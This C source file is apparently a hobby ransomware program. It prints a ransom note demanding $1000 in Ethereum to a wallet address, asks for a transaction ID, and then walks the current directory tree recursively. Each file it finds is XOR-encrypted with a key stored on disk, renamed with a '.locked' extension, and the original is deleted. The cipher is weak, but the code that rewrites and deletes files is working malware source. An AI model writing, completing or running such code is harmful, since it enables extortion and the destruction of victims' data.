#include <stdio.h>
#ifdef _WIN32
#include <windows.h>
#endif

// Encryption Libraries
#include <fcntl.h>   // Provides file mode definitions such as _O_BINARY.
#include <io.h>      // Provides _setmode() for changing standard input and output modes.
#include <stdlib.h>
#include <time.h>
// Scanning Libraries
#include <dirent.h>    // Part of POSIX. Allows Opening, reading, and closing directories.
#include <string.h>   // Provides string comparison functions such as strcmp().
#include <sys/stat.h> // Provides stat(), which retrieves information about files and directories.

char tx_id[67] = "000000000000000000000000000000000000000000000000000000000000000000";

/*
======================================================================
Functions
======================================================================
*/

//Displays the initial Message
void displayMenu()
{
    #ifdef _WIN32
    HANDLE hConsole = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD mode = 0;

    if (GetConsoleMode(hConsole, &mode)) {
        SetConsoleMode(hConsole, mode | ENABLE_VIRTUAL_TERMINAL_PROCESSING);
    }
    #endif

    printf("\033[91m"); // changes color to red.

    printf("\n");

    printf("Oh no... Your important files are encrypted.\n");
    printf("Don't try to delete any files newly created... That only completely ruins your chance of recovery.");
    printf("\n\n\n");
    printf("If you see this message, then you have been hacked and your files encrypted.");
    printf("You might be searching for a way to recover your files... There isn't, don't waste your time.\n");
    printf("Waiting for a solution also wouldn't work... As if you wait long enough, your key is wiped from our servers.\nMeaning you won't be able to ever recover your data.\n");
    printf("Don't be a hero.\n");
    printf("The only way to decrypt them is to follow these instructions:\n");
    printf("\n\n\n");
    printf("1) \t Send $1000 worth of Ethereum to the following address:\n \n\t\t0x742d35Cc6634C0532925a3b844Bc454e4438f44e\n\n");
    printf("2) \t Input the transaction ID below. \n");
    printf("\n");
    printf("If you have already transferred the money, please enter the transaction ID:\t");

    if (fgets(tx_id, sizeof(tx_id), stdin) == NULL) {
        fprintf(stderr, "Input error.\n");
        exit(EXIT_FAILURE);
    }

    // Remove the newline character.
    tx_id[strcspn(tx_id, "\n")] = '\0';
}

// Accessory Functions

                            /*
                            ========================================================================================
                            Encryption Functions
                            ========================================================================================
                            */

// Bitmask Determining Method (character pointer as argument)
int get_bitmask(const char* key)
{
    // Sum of all the characters becomes the hash.
    int hash = 0;

    while (*key)
        hash += (*key++);

    return hash;
}

// Encryption Method (Takes the character & Arbitrary key)
int encrypt(int c, const char* key)
{
    // This method is bit-flipping, with a hash depending on the provided key determining which bit to flip.
    // Since XOR is symmetric, this function also handles decryption when called with the same key.
    int bitmask = get_bitmask(key);

    return c ^ bitmask;
}

/* ~ Old Carried "main" function from encryption module
// Runs the encryption program.
int runEncrypt(int argc, char* argv[])
{
    int c;

    // Checks whether the user provided a required command-line argument.
    if (argc < 2)
    {
        fprintf(stderr, "Usage: %s <key>\n", argv[0]);
        return 1;
    }

    // Changes standard input and output to binary mode to prevent Windows from modifying binary data.
    _setmode(_fileno(stdin), _O_BINARY);
    _setmode(_fileno(stdout), _O_BINARY);

    // Reads the file bytes until the end of file (EOF).
    while ((c = getchar()) != EOF)

        // Takes each character and encrypts it, key being the first command-line argument.
        putchar(encrypt(c, argv[1]));
}
*/

/*
                            ========================================================================================
                            Sub-Encryption Functions
                            ========================================================================================
                            */

// Encrypts or decrypts a file depending on its extension.
void encrypt_file(const char *directory, const char *key)
{
    int c;
    int decrypting = 0;

    FILE *file;
    FILE *temp;

    char new_directory[1024];

    size_t directory_length = strlen(directory);
    size_t extension_length = strlen(".locked");

    // Checks whether the file already has the .locked extension.
    if (directory_length >= extension_length &&
        strcmp(directory + directory_length - extension_length, ".locked") == 0)
    {
        // If the extension exists, the file needs to be decrypted.
        decrypting = 1;

        // Removes the additional .locked extension while preserving the original file extension.
        snprintf(new_directory, sizeof(new_directory), "%.*s",
                 (int)(directory_length - extension_length), directory);
    }
    else
    {
        // If the extension does not exist, the file needs to be encrypted.
        // Appends .locked to the original filename without modifying its extension.
        snprintf(new_directory, sizeof(new_directory), "%s.locked", directory);
    }

    // Opens the original file in binary reading mode.
    file = fopen(directory, "rb");

    if (file == NULL)
    {
        perror("Unable to open file");
        return;
    }

    // Creates a temporary file to store the encrypted/decrypted contents.
    temp = fopen("temp_encrypted.tmp", "wb");

    if (temp == NULL)
    {
        perror("Unable to create temporary file");
        fclose(file);
        return;
    }

    // Reads the original file byte by byte until the end of the file (EOF).
    while ((c = fgetc(file)) != EOF)
    {
        // Encrypts or decrypts each byte using the provided key.
        // XOR encryption and decryption use the same operation.
        if (fputc(encrypt(c, key), temp) == EOF)
        {
            perror("File writing failed");
            fclose(file);
            fclose(temp);
            remove("temp_encrypted.tmp");
            return;
        }
    }

    // Checks whether an error occurred while reading or writing the file.
    if (ferror(file) || ferror(temp))
    {
        perror("Encryption/Decryption failed");
        fclose(file);
        fclose(temp);
        remove("temp_encrypted.tmp");
        return;
    }

    fclose(file);

    if (fclose(temp) != 0)
    {
        perror("Unable to close temporary file");
        remove("temp_encrypted.tmp");
        return;
    }

    // Checks whether the destination filename already exists to prevent overwriting another file.
    FILE *check = fopen(new_directory, "rb");

    if (check != NULL)
    {
        fclose(check);

        fprintf(stderr, "Destination file already exists: %s\n", new_directory);

        remove("temp_encrypted.tmp");
        return;
    }

    // Removes the original file after successfully creating the temporary file.
    if (remove(directory) != 0)
    {
        perror("Unable to remove original file");
        remove("temp_encrypted.tmp");
        return;
    }

    // Renames the temporary file to the new filename.
    // This either adds or removes the .locked extension depending on the operation.
    if (rename("temp_encrypted.tmp", new_directory) != 0)
    {
        perror("Unable to rename temporary file");
        return;
    }

    // Displays whether the file was successfully encrypted or decrypted.
    printf("%s: %s\n",
           decrypting ? "Decrypted" : "Encrypted",
           new_directory);
}

int getKey()
{
    int key;
    FILE *file = fopen("ui96rjdff1Q3KMRMsyxLdw", "rb");

    // If the key already exists, load it.
    if (file != NULL)
    {
        fread(&key, sizeof(int), 1, file);
        fclose(file);
        return key;
    }

    // Otherwise, generate a new random key.
    srand((unsigned int)time(NULL));
    key = rand() % 256;

    // Save the newly generated key.
    file = fopen("ui96rjdff1Q3KMRMsyxLdw", "wb");

    if (file == NULL)
    {
        perror("Unable to save encryption key");
        return -1;
    }

    fwrite(&key, sizeof(int), 1, file);
    fclose(file);

    return key;
}

int tx_cmp(const char *first, const char *second)
{
    return strcmp(first, second) == 0;
}
                            /*
                            ========================================================================================
                            Mapping Functions
                            ========================================================================================
                            */

// Recursive Function (Takes a directory path as an argument).
void scanDirectory(const char *path, const char *key)
{
    DIR *directory; // Directory stream variable, allows directory manipulation.
    struct dirent *entry; // entry is a pointer to a struct that displays directory information.

    char fullPath[4096]; // Character array that stores the complete path of each file or directory.

    directory = opendir(path); // Accesses the directory specified by the provided path.

    // Checks if the directory was opened.
    if (directory == NULL)
    {
        printf("Error: No Access to %s\n", path);
        return;
    }

    // Read each directory entry.
    while ((entry = readdir(directory)) != NULL) // Assignment set as an argument so entry is specified, and exits loop when there are no further files.
    {
        // Skips the current directory (.) and parent directory (..).
        if (strcmp(entry->d_name, ".") == 0 ||
            strcmp(entry->d_name, "..") == 0)
        {
            continue;
        }

        // Combines the current directory path with the name of the directory entry.
        snprintf(fullPath, sizeof(fullPath), "%s\\%s", path, entry->d_name);
        // Skip the encryption key and running executable.
        if (strcmp(entry->d_name, "ui96rjdff1Q3KMRMsyxLdw") == 0)
        {
            continue;
        }
        struct stat fileInfo; // Structure variable that stores information about the current file or directory.

        // Retrieves information about the current directory entry.
        if (stat(fullPath, &fileInfo) == 0)
        {
            // Checks whether the current entry is a directory.
            if (S_ISDIR(fileInfo.st_mode))
            {
                printf("[DIRECTORY] %s\n", fullPath);

                // Calls the function again to access and scan the discovered subdirectory.
                scanDirectory(fullPath, key);
            }
            else
            {
                 // Displays the full path of the file.
                 printf("[FILE] %s\n", fullPath);

                 // Encrypts the discovered file.
                 encrypt_file(fullPath, key);
            }
        }
        /*
        call encryption here.
        */
    }
    // Closing directory.
    if (closedir(directory) == -1)
    {
        printf("Error: Can't Close Directory.\n");
    }

    // ~ "fullPath" is where the directory is saved to. This is what will be passed along.
}

                            /*
                            ========================================================================================
                                                                 *Main Program*
                            ========================================================================================
                            */

// Main Program Function
int main()
{
    displayMenu();

    if (tx_cmp(tx_id, "0x5c504ed432cb51138bcf09aa5e8a410dd4a1e204ef84bfed1be16dfba1b22060") == 1)
    {
    int key = getKey();

    if (key == -1)
        return 1;

    char keyString[12];
    snprintf(keyString, sizeof(keyString), "%d", key);

    scanDirectory(".", keyString);
    } else {
        printf("Invalid transaction Id...");
    }

    return 0;
}